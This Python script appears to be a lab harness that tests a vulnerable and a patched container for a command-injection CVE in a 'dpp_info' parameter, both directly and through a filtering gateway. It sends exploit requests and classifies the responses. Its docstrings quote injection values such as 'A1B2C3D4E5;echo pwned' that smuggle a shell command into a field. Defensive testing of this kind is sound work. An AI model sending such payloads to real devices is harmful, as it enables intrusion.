#!/usr/bin/env python3
r"""Direct (no gateway) victim harness for CVE-2026-155980, and the probe set both harnesses share.

Three modes, one sentence each:

  `check --arm X`    sends *every request the store entry declares* to the live container and compares
                     each answer with the row `build-vhost.py` recorded from `app/ezmesh.py` (status plus
                     body sha256). This is `check-vuln.txt` / `check-patched.txt`: the proof that the
                     container being A/B'd is the container the repository describes - the thing a
                     hand-written vhost cannot prove (lab/apim-139934 records an image that served a page
                     its own spec did not contain, and lab/iis-145705 an arm answered by a different
                     vhost).
  `exploit --arm X`  sends the exploit requests and prints *the injection outcome*: the command the
                     handler built from `dpp_info` and the stdout captured from it, which on the vuln arm
                     carries the injected command's output and on the patched arm carries only what
                     `wifi_dpp` itself prints. The gateway can prove a request was answered inline; only
                     the origin can prove what would have run there.
  `--print-probes`   the probe list, derived from the entry's fixture lists, so the A/B replays exactly
                     the requests the entry declares (friction-97: wire the probe to the store, not to a
                     copy).

`classify()` lives here rather than in gw-ab.py because both harnesses must label a response the same way
for the two evidence sets to mean the same thing: `gateway-inline:<verdict>` (the deception response,
identified by its `X-Fleet-Filter-Deception` header), `origin-<status>` (identified by the victim's own
`Server: TRENDBrowser/2.18B03`), and `not-the-vhost-answer` for anything else.

Usage:
  ./poc.py --arm vuln   check    [--url http://10.20.0.226:8190] [--out FILE]
  ./poc.py --arm patched exploit [--url http://10.20.0.226:8191] [--out FILE]
  ./poc.py --print-probes
"""
import argparse
import base64
import hashlib
import http.client
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_store_entry as gse                                   # noqa: E402  the fixtures, one source
import app.ezmesh as ezmesh                                     # noqa: E402  the victim's own banner

ARMS = gse.ARMS
# The address, not the name: `ff-apache02` has no DNS entry on the host that runs this harness, which is
# why lab/manifest.json carries both `host` and `ip` - a default built from the name fails every probe
# with `Name or service not known` and looks like a dead victim.
DEFAULT_URL = {"vuln": "http://%s:%d" % (gse.VICTIM_IP, gse.PORTS["vuln"]),
               "patched": "http://%s:%d" % (gse.VICTIM_IP, gse.PORTS["patched"])}
DECEPTION_HEADER = "x-fleet-filter-deception"
SURFACE_VARIANT = "ezmesh_connect_surface"


def sha(text_or_bytes):
    raw = text_or_bytes if isinstance(text_or_bytes, bytes) else str(text_or_bytes).encode("utf-8", "replace")
    return hashlib.sha256(raw).hexdigest()


def ask(url, method, target, body=None, timeout=10):
    """One HTTP exchange: (status, {lower-cased headers}, body bytes).

    `Host` comes from the url's authority, so the identical call talks to the victim at
    10.20.0.226:8190 and to a gateway listener at 127.0.0.1:8834 that fronts it. The request line and
    the Host header are what the gateway matches on, so a second implementation for the gateway side - as
    this file used to have - is a second set of bytes to compare, and the first version of it sent
    `Host: 127.0.0.1:8834` where the A/B needed the authority it was actually dialling.
    """
    scheme, _, rest = url.partition("://")
    authority = rest.split("/")[0]
    if ":" in authority:
        host, _, port_text = authority.rpartition(":")
        port = int(port_text)
    else:
        host, port = authority, (443 if scheme == "https" else 80)
    connection = http.client.HTTPConnection(host, port, timeout=timeout)
    headers = {"Host": authority, "User-Agent": "curl/8.14.1", "Accept": "*/*"}
    if body is not None and method.upper() == "POST":
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    connection.request(method.upper(), target, body=body, headers=headers)
    response = connection.getresponse()
    payload = response.read()
    got = {k.lower(): v for k, v in response.getheaders()}
    connection.close()
    return response.status, got, payload


def classify(status, headers, body):
    """What answered: the gateway, the origin, or something that must not be reported as a pass."""
    if DECEPTION_HEADER in headers:
        return "gateway-inline:%s" % headers[DECEPTION_HEADER]
    if headers.get("server", "").startswith(ezmesh.SERVER.split("/")[0] + "/"):
        return "origin-%d" % status
    return "not-the-vhost-answer"


def spec_for(arm):
    path = os.path.join(HERE, "app", "arms", "%s.json" % arm)
    if not os.path.isfile(path):
        raise SystemExit("poc.py: no %s - run build-vhost.py first" % path)
    with open(path) as handle:
        return json.load(handle)


def check(arm, url):
    """Every declared route against the live arm, compared with the recorded answer."""
    spec = spec_for(arm)
    lines, problems = [], 0
    for row in spec["routes"]:
        status, headers, payload = ask(url, row["method"], row["request"], row.get("request_body"))
        recorded = row.get("response_sha256") or sha(row.get("response", ""))
        same = sha(payload) == recorded
        if not same:
            problems += 1
        lines.append("%-6s %s%s -> %d %s %s %s" % (
            row["method"], row["request"],
            (" body_sha=%s" % sha(row["request_body"])[:8]) if row.get("request_body") else "-",
            status, sha(payload)[:8], "OK" if same else "MISMATCH(expected %s)" % recorded[:8],
            classify(status, headers, payload)))
    header = "%s check: %d declared routes against %s, %d mismatches" % (
        arm, len(spec["routes"]), url, problems)
    return header + "\n" + "\n".join(lines) + "\n", problems


def exploit(arm, url):
    """The exploit requests only, with the built command and its captured stdout quoted from the answer.

    The answer body is JSON with `command` and a base64 `command_stdout` (app/ezmesh.py renders it, and
    build-vhost.py records the same bytes into app/arms/<arm>.json), so this reads the live response
    rather than the spec: the transcript then says what the running container says, and the spec is only
    used to enumerate which requests to send.
    """
    spec = spec_for(arm)
    lines, effects = [], 0
    for row in spec["routes"]:
        if row["group"] != "positive" or row["variant"] == SURFACE_VARIANT:
            continue
        status, headers, payload = ask(url, row["method"], row["request"], row.get("request_body"))
        text = payload.decode("utf-8", "replace")
        injected = _injected_output(text)
        if injected:
            effects += 1
        lines.append("%s %s%s\n    status    %d\n    command   %s\n    output    %s\n    injected  %s\n"
                     "    sha256    %s"
                     % (row["method"], row["request"],
                        " body=%r" % row["request_body"] if row.get("request_body") else "",
                        status, _field(text, "command") or "-",
                        _stdout_of(text).replace("\n", "\\n") or "(none)",
                        injected.replace("\n", "\\n") or "(none)", sha(payload)[:16]))
    # The verdict is computed from the responses rather than asserted; _injected_output says what counts.
    header = "%s exploit: %d exploit requests against %s (the dpp_info spellings the entry declares)" % (
        arm, len(lines), url)
    exploited = effects > 0
    if arm == "vuln":
        verdict = "EXPLOITED" if exploited else "NOT-VULNERABLE"
    else:
        verdict = "NOT-VULNERABLE" if not exploited else "STILL_EXPLOITABLE"
    footer = "verdict: %s (%d of %d responses carried output the injected command produced, arm %s)" % (
        verdict, effects, len(lines), arm)
    return header + "\n" + "\n".join(lines) + "\n" + footer + "\n"


def _field(text, key):
    """One string field out of a rendered answer body, or '' when the body is not an answer."""
    try:
        document = json.loads(text)
    except ValueError:
        return ""
    value = document.get(key)
    return value if isinstance(value, str) else ""


def _stdout_of(text):
    """The captured stdout of the command the handler built, decoded; '' when the answer carries none."""
    encoded = _field(text, "command_stdout")
    if not encoded:
        return ""
    try:
        return base64.b64decode(encoded).decode("utf-8", "replace")
    except Exception:                                           # noqa: BLE001 - transcript, not a test
        return encoded


def _injected_output(text):
    """The part of the captured stdout that the handler's own program did not print by itself.

    `wifi_dpp --uri <value>` prints exactly one line, `dpp-uri=<value>`. Any other line in the captured
    stdout is output some *other* command produced, which is what an injection looks like: on the vuln arm
    `A1B2C3D4E5;echo pwned` prints `dpp-uri=A1B2C3D4E5` *and* `pwned`, because the `;` ended the first
    command and `echo pwned` ran. On the patched arm the same value is quoted, only the first command runs,
    and nothing extra is printed - so this returns '' there, and the two arms' transcripts differ in exactly
    the column the CVE is about.

    A quoted value (`dpp_info=%22%3Bid%3B`) is the case the ledger states rather than hides: the vuln arm's
    unquoted line loses the quotes the shell put around the argument, so it prints `dpp-uri=;id;` where the
    patched arm prints `dpp-uri=";id;"`. That difference shows in the `command`/`output` columns and is not
    counted here as injected output, because no second command ran (see the correction recorded in the
    ledger entry for this lane).
    """
    return "\n".join(line for line in _stdout_of(text).split("\n")
                     if line and not line.startswith("dpp-uri="))


def probe_groups():
    """{"positive": [...], "negative": [...]} - the declared requests, grouped as the tests group them.

    The grouped view exists because gw-ab.py must label every response row with the fixture group it came
    from. Deriving it from the arm spec's response fields instead (as lab/dlink-151073's first version
    did) labelled every URI probe `control`, which is the same class of mistake as a check that compared
    nothing: real numbers answering a different question.
    """
    grouped = {"positive": [], "negative": []}
    for probe, group in _probes():
        grouped[group].append(probe)
    return grouped


def _probes():
    """[((method, target, body), group)] - the entry's fixtures expressed as requests, deduplicated."""
    found, seen = [], set()

    def add(probe, group):
        if probe not in seen:
            seen.add(probe)
            found.append((probe, group))

    for variant in gse.entry_document()["variants"]:
        match = variant["match"]
        if "uri_regex" in match:
            methods = match.get("method", ["GET"])
            for group in ("positive", "negative"):
                for uri in variant["tests"][group]:
                    for method in methods:
                        # The A/B sends one method per URI for the body-shaped variant's URIs and adds the
                        # HEAD spelling of the first positive, the way lab/f5-145717 handles "HEAD carried
                        # GET's body where the vhost had none" - the gateway matches the same rule either
                        # way and doubling the table would double the rows without a distinct request.
                        if variant["name"] == "ezmesh_dpp_info_query" and method == "POST":
                            continue
                        add((method, uri, None), group)
            if variant["name"] == "ezmesh_dpp_info_query":
                add(("HEAD", variant["tests"]["positive"][0], None), "positive")
        else:
            # A body_marker variant's fixtures are bodies, so each is a POST to the handler the variant
            # names; an empty-body fixture is a statement about the matcher, not a request to send.
            for group in ("positive", "negative"):
                for body in variant["tests"][group]:
                    if body:
                        add(("POST", gse.HANDLER_URL, body), group)
    return found


def store_probes():
    """[(method, target, body)] - every request the entry declares, from the entry's own fixture lists."""
    return [probe for probe, _group in _probes()]


def main(argv=None):
    parser = argparse.ArgumentParser(description="direct victim harness for CVE-2026-155980")
    parser.add_argument("--arm", choices=ARMS, help="which arm to talk to")
    parser.add_argument("mode", nargs="?", choices=("check", "exploit"), help="what to run")
    parser.add_argument("--url", help="base url (default: the victim address in gen_store_entry.py)")
    parser.add_argument("--out", help="write the transcript here as well as stdout")
    parser.add_argument("--print-probes", action="store_true", help="print the shared probe list and exit")
    args = parser.parse_args(argv)
    if args.print_probes:
        sys.stdout.write(json.dumps([list(p) for p in store_probes()], indent=1) + "\n")
        return 0
    if not args.arm or not args.mode:
        parser.error("--arm and mode are required (or --print-probes)")
    url = args.url or DEFAULT_URL[args.arm]
    if args.mode == "check":
        text, problems = check(args.arm, url)
    else:
        text = exploit(args.arm, url)
        problems = 0
    sys.stdout.write(text)
    if args.out:
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text)
    return 0 if problems == 0 else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
